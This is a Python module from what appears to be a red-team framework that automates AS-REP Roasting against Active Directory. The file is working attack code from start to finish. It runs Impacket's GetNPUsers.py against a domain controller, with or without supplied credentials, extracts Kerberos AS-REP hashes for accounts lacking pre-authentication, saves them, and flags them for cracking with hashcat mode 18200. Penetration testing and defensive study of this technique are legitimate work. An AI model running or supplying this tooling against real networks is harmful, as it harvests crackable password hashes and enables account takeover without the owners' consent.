"""
RedTeam Framework - Module: active_directory/asreproast
AS-REP Roasting - obtain hashes for accounts without Kerberos pre-auth.
"""

from __future__ import annotations

from typing import Any, Dict, List

from framework.modules.base import BaseModule, Finding, ModuleResult, Severity


class ASREPRoastModule(BaseModule):

    def info(self) -> Dict[str, Any]:
        return {
            "name": "asreproast",
            "description": (
                "Perform AS-REP Roasting to capture Kerberos AS-REP hashes for "
                "accounts that do not require pre-authentication. "
                "Uses Impacket's GetNPUsers.py."
            ),
            "author": "RTF Core Team",
            "category": "active_directory",
            "version": "1.0",
            "references": [
                "https://github.com/fortra/impacket",
                "https://attack.mitre.org/techniques/T1558/004/",
            ],
            "tags": ["kerberos", "asrep", "credential-access"],
        }

    def _declare_options(self) -> None:
        self._register_option("domain", "AD domain FQDN", required=True)
        self._register_option("dc_ip", "Domain Controller IP", required=True)
        self._register_option(
            "users_file",
            "Path to file containing usernames (one per line). Leave empty to enumerate automatically.",
            required=False,
            default="",
        )
        self._register_option("username", "Authenticated username for enumeration (optional)", required=False, default="")
        self._register_option("password", "Authenticated password for enumeration (optional)", required=False, default="")
        self._register_option("output_file", "Save captured hashes to file", required=False, default="")
        self._register_option("format", "Hash output format (hashcat or john)", required=False, default="hashcat", choices=["hashcat", "john"])
        self._register_option("timeout", "Timeout in seconds", required=False, default=120, type=int)

    async def run(self) -> ModuleResult:
        domain: str = self.get("domain")
        dc_ip: str = self.get("dc_ip")
        users_file: str = self.get("users_file")
        username: str = self.get("username")
        password: str = self.get("password")
        output_file: str = self.get("output_file")
        fmt: str = self.get("format")
        timeout: int = self.get("timeout")

        self.require_tool("GetNPUsers.py")

        cmd = [
            "GetNPUsers.py",
            f"{domain}/",
            "-dc-ip", dc_ip,
            "-format", fmt,
            "-no-pass",
        ]

        if users_file:
            cmd += ["-usersfile", users_file]

        if username and password:
            # Authenticated enumeration (finds all accounts without pre-auth)
            cmd = [
                "GetNPUsers.py",
                f"{domain}/{username}:{password}",
                "-dc-ip", dc_ip,
                "-format", fmt,
                "-request",
            ]

        if output_file:
            cmd += ["-outputfile", output_file]

        stdout, stderr, rc = await self.run_command_async(cmd, timeout=timeout)

        hashes: List[str] = [
            line.strip()
            for line in stdout.splitlines()
            if line.strip().startswith("$krb5asrep$")
        ]

        findings: List[Finding] = []
        if hashes:
            findings.append(
                self.make_finding(
                    title=f"AS-REP hashes captured ({len(hashes)} accounts)",
                    target=domain,
                    severity=Severity.CRITICAL,
                    description=(
                        f"{len(hashes)} account(s) do not require Kerberos pre-authentication. "
                        f"Crack with hashcat mode 18200."
                    ),
                    evidence={
                        "hash_count": len(hashes),
                        "sample": hashes[0][:80] + "..." if hashes else "",
                        "format": fmt,
                    },
                    tags=["asreproast", "kerberos", "credential-access"],
                )
            )

        return ModuleResult(
            success=True,
            output={
                "hashes_captured": len(hashes),
                "hashes": hashes,
                "output_file": output_file,
            },
            findings=findings,
            raw_output=stdout,
        )
